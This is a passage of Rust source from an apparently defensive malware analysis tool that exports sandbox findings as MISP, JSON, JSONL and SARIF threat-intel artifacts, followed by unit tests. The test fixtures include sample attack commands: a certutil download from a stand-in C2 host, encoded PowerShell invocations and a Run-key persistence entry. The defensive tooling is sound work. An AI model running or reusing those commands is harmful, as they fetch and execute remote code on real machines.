                .trim_start_matches("misp-attr--"),
            "category": category,
            "type": attr_type,
            "value": value,
            "comment": comment,
            "to_ids": to_ids
        }));
        };

    push_attr(
        "Payload delivery",
        "sha256",
        &report.sample_sha256,
        &format!("KineDex sample ({})", report.case_id),
        true,
    );
    if let Some(imph) = report
        .static_pe
        .as_ref()
        .and_then(|pe| pe.import_hash.as_deref())
    {
        push_attr(
            "Payload installation",
            "imphash",
            imph,
            "PE Import Hash",
            true,
        );
    }
    for dom in &report.iocs.domains {
        push_attr(
            "Network activity",
            "domain",
            dom,
            "Observed DNS query",
            true,
        );
    }
    for ep in &report.iocs.network_endpoints {
        let attr_type = if ep.contains(':') {
            "ip-dst|port"
        } else {
            "ip-dst"
        };
        push_attr(
            "Network activity",
            attr_type,
            ep,
            "Observed C2 / network endpoint",
            true,
        );
    }
    for file in &report.iocs.dropped_files {
        let path_only = file.split(" [sha256=").next().unwrap_or(file).trim();
        push_attr(
            "Payload installation",
            "filename",
            path_only,
            "Dropped file in guest VM",
            true,
        );
    }
    for reg in &report.iocs.registry_keys {
        push_attr(
            "Persistence mechanism",
            "regkey",
            reg,
            "Registry persistence write",
            false,
        );
    }
    for ja3 in &report.iocs.ja3_hashes {
        push_attr(
            "Network activity",
            "ja3-fingerprint-md5",
            ja3,
            "Observed TLS ClientHello JA3 MD5",
            true,
        );
    }
    for ja4 in &report.iocs.ja4_hashes {
        push_attr(
            "Network activity",
            "other",
            ja4,
            "TLS JA4 fingerprint",
            true,
        );
    }
    for req in &report.iocs.http_requests {
        push_attr(
            "Network activity",
            "text",
            req,
            "Observed HTTP request metadata",
            false,
        );
    }
    for mutx in &report.iocs.mutexes_and_pipes {
        push_attr(
            "Artifacts dropped",
            "mutex",
            mutx,
            "Mutex or named pipe indicator",
            false,
        );
    }
    for dec in &report.decoded_commands {
        push_attr(
            "Artifacts dropped",
            "comment",
            &format!("[{}] {}", dec.source, dec.decoded_text),
            "Decoded PowerShell/Base64 payload",
            false,
        );
    }

    let mut misp_tags: Vec<Value> = report
        .tags
        .iter()
        .map(|t| json!({ "name": format!("kinedex:{t}") }))
        .collect();
    let mut seen_mitre = BTreeSet::new();
    for f in &report.findings {
        if let Some(id) = f.mitre_technique.split_whitespace().next()
            && id.starts_with('T')
            && seen_mitre.insert(id.to_string())
        {
            misp_tags.push(json!({ "name": format!("mitre-attack-pattern:{id}") }));
        }
    }

    let event = json!({
        "Event": {
            "uuid": deterministic_stix_id("misp-ev", &report.case_id)
                .trim_start_matches("misp-ev--"),
            "info": format!("KineDex Sandbox Analysis: {} ({}/100)", report.case_id, report.risk_score),
            "date": today,
            "threat_level_id": threat_level_id,
            "analysis": "2",
            "Attribute": attributes,
            "Tag": misp_tags
        }
    });
    serde_json::to_string_pretty(&event).unwrap_or_else(|_| "{}".to_string()) + "\n"
}

/// Export a clean SOAR/SIEM-ready JSON IOC feed (`iocs.json`).
pub fn render_iocs_json(report: &AnalysisReport) -> String {
    let mitre_techniques: BTreeSet<String> = report
        .findings
        .iter()
        .filter_map(|f| {
            f.mitre_technique
                .split_whitespace()
                .next()
                .map(str::to_string)
        })
        .collect();
    let payload = json!({
        "schemaVersion": 1,
        "caseId": report.case_id,
        "sampleSha256": report.sample_sha256,
        "sampleSizeBytes": report.sample_size_bytes,
        "riskScore": report.risk_score,
        "verdict": report.verdict,
        "tags": report.tags,
        "capabilities": report.capabilities,
        "importHash": report.static_pe.as_ref().and_then(|p| p.import_hash.as_deref()),
        "richHash": report.static_pe.as_ref().and_then(|p| p.rich_hash.as_deref()),
        "masqueradeHint": report.static_pe.as_ref().and_then(|p| p.masquerade_hint.as_deref()),
        "overlayPayloadType": report.static_pe.as_ref().and_then(|p| p.overlay_payload_type.as_deref()),
        "versionInfo": report.static_pe.as_ref().and_then(|p| p.version_info.as_ref()),
        "forwardedExports": report.static_pe.as_ref().map(|p| &p.forwarded_exports).unwrap_or(&Vec::new()),
        "claimedChecksum": report.static_pe.as_ref().and_then(|p| p.claimed_checksum),
        "computedChecksum": report.static_pe.as_ref().and_then(|p| p.computed_checksum),
        "staticLnk": report.static_lnk,
        "mitreTechniques": mitre_techniques.into_iter().collect::<Vec<_>>(),
        "iocs": report.iocs,
        "decodedCommands": report.decoded_commands,
        "quarantinedArtifacts": report.quarantined_artifacts,
    });
    serde_json::to_string_pretty(&payload).unwrap_or_else(|_| "{}".to_string()) + "\n"
}

/// Export findings in OASIS SARIF v2.1.0 format for CI/CD, GitHub Code Scanning, and SIEM/SOAR tools.
pub fn render_sarif_report(report: &AnalysisReport) -> String {
    let sarif_level = |sev: Severity| match sev {
        Severity::Critical | Severity::High => "error",
        Severity::Medium => "warning",
        Severity::Low | Severity::Info => "note",
    };

    let mut seen_rules = BTreeSet::new();
    let mut rules_json = Vec::new();
    for f in &report.findings {
        if seen_rules.insert(f.rule_id.as_str()) {
            rules_json.push(json!({
                "id": f.rule_id,
                "name": f.title,
                "shortDescription": { "text": f.title },
                "defaultConfiguration": { "level": sarif_level(f.severity) },
                "properties": {
                    "tags": ["security", "malware-analysis", f.mitre_technique],
                    "severity": f.severity.label()
                }
            }));
        }
    }

    let results_json: Vec<Value> = report
        .findings
        .iter()
        .map(|f| {
            let ev_preview = if f.evidence.is_empty() {
                String::new()
            } else {
                let slice: Vec<&str> = f.evidence.iter().take(3).map(String::as_str).collect();
                format!(" | Evidence: {}", slice.join("; "))
            };
            json!({
                "ruleId": f.rule_id,
                "level": sarif_level(f.severity),
                "message": {
                    "text": format!("[{}] {} — {}{}", f.severity.label(), f.title, f.mitre_technique, ev_preview)
                },
                "locations": [{
                    "physicalLocation": {
                        "artifactLocation": { "uri": report.case_id }
                    }
                }],
                "properties": {
                    "mitreTechnique": f.mitre_technique,
                    "evidence": f.evidence
                }
            })
        })
        .collect();

    let payload = json!({
        "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
        "version": "2.1.0",
        "runs": [{
            "tool": {
                "driver": {
                    "name": "KineDex",
                    "version": env!("CARGO_PKG_VERSION"),
                    "fullName": "KineDex Dynamic & Static Malware Analyzer",
                    "informationUri": "https://github.com/dRafaleD/KineDex",
                    "rules": rules_json
                }
            },
            "results": results_json,
            "properties": {
                "caseId": report.case_id,
                "sampleSha256": report.sample_sha256,
                "riskScore": report.risk_score,
                "verdict": report.verdict,
                "tags": report.tags,
                "capabilities": report.capabilities,
                "peMitigations": report.static_pe.as_ref().map(|p| &p.mitigations)
            }
        }]
    });
    serde_json::to_string_pretty(&payload).unwrap_or_else(|_| "{}".to_string()) + "\n"
}

/// Merge multiple analysis or triage reports into a single OASIS SARIF v2.1.0 document for batch/directory CI output.
pub fn merge_sarif_reports(reports: &[&AnalysisReport], mode: &str) -> String {
    if reports.len() == 1 {
        return render_sarif_report(reports[0]);
    }
    let mut seen_rule_ids = BTreeSet::new();
    let mut merged_rules = Vec::new();
    let mut merged_results = Vec::new();
    for report in reports {
        let raw = render_sarif_report(report);
        if let Ok(val) = serde_json::from_str::<Value>(&raw)
            && let Some(run) = val
                .get("runs")
                .and_then(|r| r.as_array())
                .and_then(|a| a.first())
        {
            if let Some(rules) = run
                .get("tool")
                .and_then(|t| t.get("driver"))
                .and_then(|d| d.get("rules"))
                .and_then(|r| r.as_array())
            {
                for rule in rules {
                    if let Some(id) = rule.get("id").and_then(|v| v.as_str())
                        && seen_rule_ids.insert(id.to_string())
                    {
                        merged_rules.push(rule.clone());
                    }
                }
            }
            if let Some(results) = run.get("results").and_then(|r| r.as_array()) {
                merged_results.extend(results.iter().cloned());
            }
        }
    }
    let payload = json!({
        "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
        "version": "2.1.0",
        "runs": [{
            "tool": {
                "driver": {
                    "name": "KineDex",
                    "version": env!("CARGO_PKG_VERSION"),
                    "fullName": "KineDex Dynamic & Static Malware Analyzer",
                    "informationUri": "https://github.com/dRafaleD/KineDex",
                    "rules": merged_rules
                }
            },
            "results": merged_results,
            "properties": {
                "mode": mode,
                "sampleCount": reports.len()
            }
        }]
    });
    serde_json::to_string_pretty(&payload).unwrap_or_else(|_| "{}".to_string()) + "\n"
}

/// Render all 10 SOC/Threat-Intel & DevSecOps export formats together for one-click CLI `--format all` and GUI export.
pub fn render_all_soc_artifacts(report: &AnalysisReport) -> [(&'static str, String); 10] {
    [
        ("stix-bundle.json", render_stix_bundle(report)),
        ("iocs-defanged.txt", render_defanged_iocs(report)),
        ("summary.md", render_markdown_summary(report)),
        ("rule.yar", render_yara_rule(report)),
        ("sigma-rule.yml", render_sigma_rule(report)),
        ("attack-layer.json", render_attack_navigator_layer(report)),
        ("misp-event.json", render_misp_event(report)),
        ("iocs.json", render_iocs_json(report)),
        ("iocs.jsonl", render_iocs_jsonl(report)),
        ("sarif-report.json", render_sarif_report(report)),
    ]
}

/// Export flat NDJSON/JSONL records for all IOCs and findings suitable for SIEM ingestion (`--format iocs-jsonl`).
pub fn render_iocs_jsonl(report: &AnalysisReport) -> String {
    let mut lines = Vec::new();
    let push_row = |lines: &mut Vec<String>, kind: &str, value: &str, mitre: Option<&str>| {
        if let Ok(line) = serde_json::to_string(&serde_json::json!({
            "caseId": report.case_id,
            "sha256": report.sample_sha256,
            "kind": kind,
            "value": value,
            "mitre": mitre,
        })) {
            lines.push(line);
        }
    };
    for v in &report.iocs.domains {
        push_row(&mut lines, "domain", v, None);
    }
    for v in &report.iocs.network_endpoints {
        push_row(&mut lines, "network-endpoint", v, None);
    }
    for v in &report.iocs.http_requests {
        push_row(&mut lines, "http-request", v, None);
    }
    for v in &report.iocs.ja3_hashes {
        push_row(&mut lines, "ja3", v, None);
    }
    for v in &report.iocs.ja4_hashes {
        push_row(&mut lines, "ja4", v, None);
    }
    for v in &report.iocs.mutexes_and_pipes {
        push_row(&mut lines, "mutex-or-pipe", v, None);
    }
    for v in &report.iocs.dropped_files {
        push_row(&mut lines, "dropped-file", v, None);
    }
    for v in &report.iocs.registry_keys {
        push_row(&mut lines, "registry-key", v, None);
    }
    if let Some(bin) = &report.non_pe_binary {
        let val = format!(
            "{} {} ({}-bit {}){}",
            bin.format,
            bin.arch,
            bin.bits,
            bin.kind,
            if bin.notes.is_empty() {
                String::new()
            } else {
                format!(" [{}]", bin.notes.join(", "))
            }
        );
        push_row(&mut lines, "non-pe-binary", &val, None);
    }
    if let Some(lnk) = &report.static_lnk
        && let Some(target) = lnk.target_path.as_deref()
    {
        push_row(&mut lines, "lnk-target", target, None);
    }
    for f in &report.findings {
        push_row(
            &mut lines,
            "finding",
            &format!("{}: {}", f.rule_id, f.title),
            Some(&f.mitre_technique),
        );
    }
    if lines.is_empty() {
        String::new()
    } else {
        lines.join("\n") + "\n"
    }
}

fn sanitize_yara_ident(raw: &str) -> String {
    let cleaned: String = raw
        .chars()
        .map(|ch| if ch.is_ascii_alphanumeric() { ch } else { '_' })
        .collect();
    let trimmed = cleaned.trim_matches('_');
    if trimmed.is_empty() {
        "KineDex_Sample".to_string()
    } else if trimmed.chars().next().is_some_and(|c| c.is_ascii_digit()) {
        format!("KineDex_r_{trimmed}")
    } else {
        format!("KineDex_{trimmed}")
    }
}

fn escape_yara_string(val: &str) -> String {
    val.replace(['\r', '\n'], " ")
        .replace('\\', "\\\\")
        .replace('"', "\\\"")
}

fn escape_yaml_single(val: &str) -> String {
    format!("'{}'", val.replace(['\r', '\n'], " ").replace('\'', "''"))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::{BehavioralFinding, ExtractedIocs, Severity};

    fn sample_report() -> AnalysisReport {
        AnalysisReport {
            case_id: "kinedex-test001".to_string(),
            sample_sha256: "a".repeat(64),
            sample_size_bytes: 2048,
            risk_score: 85,
            verdict: "Yüksek Riskli / Şüpheli Davranış".to_string(),
            static_pe: None,
            findings: vec![BehavioralFinding {
                rule_id: "KDX-DYN-001".to_string(),
                title: "PowerShell Encoded".to_string(),
                mitre_technique: "T1059.001 (PowerShell)".to_string(),
                severity: Severity::High,
                evidence: vec!["powershell -enc SQBFAFgA".to_string()],
            }],
            iocs: ExtractedIocs {
                domains: vec!["c2.example.invalid".to_string()],
                network_endpoints: vec!["198.51.100.10:443".to_string()],
                dropped_files: vec![r"C:\Users\Public\drop.dll".to_string()],
                registry_keys: vec![r"HKCU\...\Run\Updater = drop.exe".to_string()],
                commands: vec!["certutil -urlcache -f http://c2.example.invalid/a.bin".to_string()],
                http_requests: Vec::new(),
                ja3_hashes: Vec::new(),
                ja4_hashes: Vec::new(),
                mutexes_and_pipes: Vec::new(),
            },
            total_events: 5,
            suite_correlation: None,
            screenshots: Vec::new(),
            decoded_commands: Vec::new(),
            quarantined_artifacts: Vec::new(),
            tags: vec![
                "c2-network".to_string(),
                "dropper".to_string(),
                "obfuscation".to_string(),
            ],
            kill_chain: vec![crate::KillChainStage {
                tactic: "Execution".to_string(),
                finding_count: 1,
                max_severity: Severity::High,
                techniques: vec!["T1059.001".to_string()],
            }],
            score_breakdown: vec![crate::ScoreContribution {
                rule_id: "KDX-DYN-001".to_string(),
                category: "dynamic".to_string(),
                severity: Severity::High,
                weight: 30,
                mitre_technique: "T1059.001 (PowerShell)".to_string(),
            }],
            console_preview: Vec::new(),
            capabilities: vec!["System Persistence".to_string()],
            static_lnk: None,
            non_pe_binary: None,
            dynamic_profile: None,
        }
    }

    #[test]
    fn defangs_urls_domains_and_stays_idempotent() {
        let url = "https://c2.example.invalid/stage2.bin";
        let defanged = defang_indicator(url);
        assert_eq!(defanged, "hxxps://c2[.]example[.]invalid/stage2[.]bin");
        assert_eq!(defang_indicator(&defanged), defanged);
        assert_eq!(
            defang_indicator("http://198.51.100.10:8080"),
            "hxxp://198[.]51[.]100[.]10:8080"
        );
    }

    #[test]
    fn stix_bundle_and_markdown_export_valid() {
        let rep = sample_report();
        let stix_raw = render_stix_bundle(&rep);
        let parsed: Value = serde_json::from_str(&stix_raw).expect("valid JSON");
        assert_eq!(parsed["type"], "bundle");
        assert_eq!(parsed["spec_version"], "2.1");
        let objects = parsed["objects"].as_array().expect("objects array");
        assert!(objects.iter().any(|o| o["type"] == "malware"));
        assert!(objects.iter().any(|o| o["type"] == "attack-pattern"));
        assert!(objects.iter().any(|o| o["type"] == "indicator"));

        let md = render_markdown_summary(&rep);
        assert!(md.contains("kinedex-test001"));
        assert!(md.contains("T1059.001"));
        assert!(md.contains("c2[.]example[.]invalid"));
        assert!(md.contains("hxxp://c2[.]example[.]invalid/a[.]bin"));
    }

    #[test]
    fn yara_and_sigma_exports_render_valid_rules() {
        let mut rep = sample_report();
        rep.static_pe = Some(crate::PeMetadata {
            is_pe: true,
            arch: "x64 (64-bit)".to_string(),
            is_dll: false,
            subsystem: "Windows CUI".to_string(),
            file_entropy: 6.4,
            high_entropy_packed_hint: false,
            sections: Vec::new(),
            compile_timestamp: None,
            pdb_path: None,
            imports: Vec::new(),
            delay_imports: Vec::new(),
            import_hash: Some("deadbeef".repeat(8)),
            export_dll_name: None,
            exports: Vec::new(),
            has_authenticode: false,
            authenticode_signer: None,
            overlay_bytes: 0,
            overlay_entropy: 0.0,
            rich_hash: None,
            rich_entries: Vec::new(),
            has_tls_callbacks: false,
            packer_sections: Vec::new(),
            timestomp_hint: None,
            version_info: None,
            is_dotnet: false,
            mitigations: crate::PeSecurityMitigations::default(),
            ep_section: Some(".text".to_string()),
            ep_outside_code_section: false,
            rwx_sections: Vec::new(),
            overlay_payload_type: None,
            truncated_sections: Vec::new(),
            masquerade_hint: None,
            forwarded_exports: Vec::new(),
            claimed_checksum: None,
            computed_checksum: None,
        });

        let yara = render_yara_rule(&rep);
        assert!(yara.contains("rule KineDex_kinedex_test001"));
        assert!(yara.contains("uint16(0) == 0x5A4D"));
        assert!(yara.contains("imphash ="));
        assert!(yara.contains("c2.example.invalid"));

        let sigma = render_sigma_rule(&rep);
        assert!(sigma.contains("title: 'KineDex Behavioral Detection - kinedex-test001'"));
        assert!(sigma.contains("detection:"));
        assert!(sigma.contains("level: critical"));
        assert!(sigma.contains("attack.t1059.001"));
    }

    #[test]
    fn attack_navigator_and_misp_exports_render_valid_json() {
        let rep = sample_report();
        let nav_raw = render_attack_navigator_layer(&rep);
        let nav: Value = serde_json::from_str(&nav_raw).expect("valid navigator JSON");
        assert_eq!(nav["domain"], "enterprise-attack");
        assert_eq!(nav["versions"]["layer"], "4.5");
        let techs = nav["techniques"].as_array().expect("techniques array");
        assert!(techs.iter().any(|t| t["techniqueID"] == "T1059.001"));

        let misp_raw = render_misp_event(&rep);
        let misp: Value = serde_json::from_str(&misp_raw).expect("valid misp JSON");
        assert_eq!(misp["Event"]["threat_level_id"], "1");
        let attrs = misp["Event"]["Attribute"]
            .as_array()
            .expect("Attribute array");
        assert!(attrs.iter().any(|a| a["type"] == "sha256"));
        assert!(attrs.iter().any(|a| a["value"] == "c2.example.invalid"));
    }

    #[test]
    fn renders_iocs_json_feed() {
        let rep = sample_report();
        let raw = render_iocs_json(&rep);
        let parsed: Value = serde_json::from_str(&raw).expect("valid iocs json");
        assert_eq!(parsed["schemaVersion"], 1);
        assert_eq!(parsed["caseId"], "kinedex-test001");
        assert_eq!(parsed["iocs"]["domains"][0], "c2.example.invalid");
        assert!(
            parsed["mitreTechniques"]
                .as_array()
                .expect("mitre")
                .iter()
                .any(|t| t == "T1059.001")
        );
    }

    #[test]
    fn renders_valid_sarif_v2_1_0_report() {
        let rep = sample_report();
        let raw = render_sarif_report(&rep);
        let parsed: Value = serde_json::from_str(&raw).expect("valid sarif json");
        assert_eq!(parsed["version"], "2.1.0");
        let runs = parsed["runs"].as_array().expect("runs");
        assert_eq!(runs.len(), 1);
        assert_eq!(runs[0]["tool"]["driver"]["name"], "KineDex");
        assert_eq!(runs[0]["results"][0]["ruleId"], "KDX-DYN-001");
        assert_eq!(runs[0]["results"][0]["level"], "error");
        let all = render_all_soc_artifacts(&rep);
        assert_eq!(all.len(), 10);
        assert!(all.iter().any(|(name, _)| *name == "iocs.jsonl"));
    }

    #[test]
    fn yara_rule_filters_synthetic_diagnostics_and_strips_prefixes() {
        let mut rep = sample_report();
        rep.findings.push(BehavioralFinding {
            rule_id: "KDX-STAT-011".to_string(),
            title: "Injection".to_string(),
            mitre_technique: "T1055 (Process Injection)".to_string(),
            severity: Severity::High,
            evidence: vec![
                "Process injection API chain (VirtualAllocEx + WriteProcessMemory + execution)"
                    .to_string(),
                "EntryPoint outside executable section (.data)".to_string(),
            ],
        });
        rep.findings.push(BehavioralFinding {
            rule_id: "KDX-NET-003".to_string(),
            title: "Beaconing".to_string(),
            mitre_technique: "T1071".to_string(),
            severity: Severity::Medium,
            evidence: vec!["DNS: c2.beacon.invalid (x4)".to_string()],
        });
        rep.findings.push(BehavioralFinding {
            rule_id: "KDX-STAT-001".to_string(),
            title: "Entropy".to_string(),
            mitre_technique: "T1027.002".to_string(),
            severity: Severity::Medium,
            evidence: vec!["file_entropy=7.91".to_string()],
        });
        rep.iocs
            .mutexes_and_pipes
            .push(r"Global\KdxPipeTest".to_string());

        let yara = render_yara_rule(&rep);
        assert!(!yara.contains("Process injection API chain"));
        assert!(!yara.contains("EntryPoint outside"));
        assert!(!yara.contains("file_entropy="));
        assert!(!yara.contains("DNS: "));
        assert!(!yara.contains("(x4)"));
        assert!(yara.contains("c2.beacon.invalid"));
        assert!(yara.contains("Global\\\\KdxPipeTest"));
        assert!(yara.contains("\"198.51.100.10\""));

        let iocs_json: Value = serde_json::from_str(&render_iocs_json(&rep)).expect("json");
        assert_eq!(iocs_json["capabilities"][0], "System Persistence");

        rep.static_lnk = Some(crate::LnkMetadata {
            is_lnk: true,
            target_path: Some(r"C:\Windows\System32\cmd.exe".to_string()),
            arguments: Some("/c powershell -enc SQBFAFgA".to_string()),
            show_command: Some("Minimized (SW_SHOWMINNOACTIVE)".to_string()),
            ..Default::default()
        });
        let md_lnk = render_markdown_summary(&rep);
        assert!(md_lnk.contains("Windows Kısayol (LNK)"));
        assert!(md_lnk.contains("cmd.exe"));
        let ioc_lnk: Value = serde_json::from_str(&render_iocs_json(&rep)).expect("json lnk");
        assert_eq!(
            ioc_lnk["staticLnk"]["targetPath"],
            r"C:\Windows\System32\cmd.exe"
        );

        let mut iocs_ja4 = sample_report();
        iocs_ja4.iocs.ja4_hashes = vec!["t13d1516h2_8daaf6152771_e5627efa2ab1".to_string()];
        iocs_ja4.non_pe_binary = Some(crate::NonPeBinaryMetadata {
            format: "ELF".to_string(),
            arch: "x86-64".to_string(),
            bits: 64,
            kind: "Shared/PIE".to_string(),
            entry_point: Some("0x401000".to_string()),
            section_count: 10,
            notes: vec!["NX enabled".to_string()],
        });
        iocs_ja4.static_lnk = rep.static_lnk.clone();
        let misp_ja4: Value =
            serde_json::from_str(&render_misp_event(&iocs_ja4)).expect("misp ja4");
        assert!(
            misp_ja4["Event"]["Attribute"]
                .as_array()
                .expect("attrs")
                .iter()
                .any(|a| a["value"] == "t13d1516h2_8daaf6152771_e5627efa2ab1"
                    && a["comment"] == "TLS JA4 fingerprint")
        );
        let ioc_ja4: Value = serde_json::from_str(&render_iocs_json(&iocs_ja4)).expect("iocs ja4");
        assert_eq!(
            ioc_ja4["iocs"]["ja4Hashes"][0],
            "t13d1516h2_8daaf6152771_e5627efa2ab1"
        );

        let jsonl = render_iocs_jsonl(&iocs_ja4);
        let rows: Vec<Value> = jsonl
            .lines()
            .map(|l| serde_json::from_str(l).expect("valid jsonl row"))
            .collect();
        assert!(rows.iter().any(|r| r["kind"] == "ja4"));
        assert!(rows.iter().any(|r| r["kind"] == "finding"));
        assert!(rows.iter().any(|r| r["kind"] == "non-pe-binary"));
        assert!(rows.iter().any(|r| r["kind"] == "lnk-target"));

        iocs_ja4.suite_correlation = Some(crate::SuiteCorrelation {
            asphdex_score: Some(26),
            asphdex_verdict: Some("low".to_string()),
            asphdex_yara_hits: vec!["RuleA".to_string()],
            asphdex_yara_coverage: Some("native-complete".to_string()),
            asphdex_behavior_attached: true,
            asphdex_mitre_techniques: vec!["T1055".to_string()],
            banshee_ioc_count: 1,
            banshee_behavior_mode: true,
            vespdex_event_count: Some(3),
            vespdex_unattributed_events: Some(1),
            sha256_verified: true,
            combined_score: 100,
            combined_verdict: "Yüksek Riskli / Şüpheli Davranış".to_string(),
        });
        let md_suite = render_markdown_summary(&iocs_ja4);
        assert!(md_suite.contains("AsphDex=`26/100`"));
        assert!(!md_suite.contains("Some("));
        let def_suite = render_defanged_iocs(&iocs_ja4);
        assert!(def_suite.contains("AsphDex=26/100"));
        assert!(def_suite.contains("VespDex=3"));
        assert!(!def_suite.contains("Some("));
    }
}
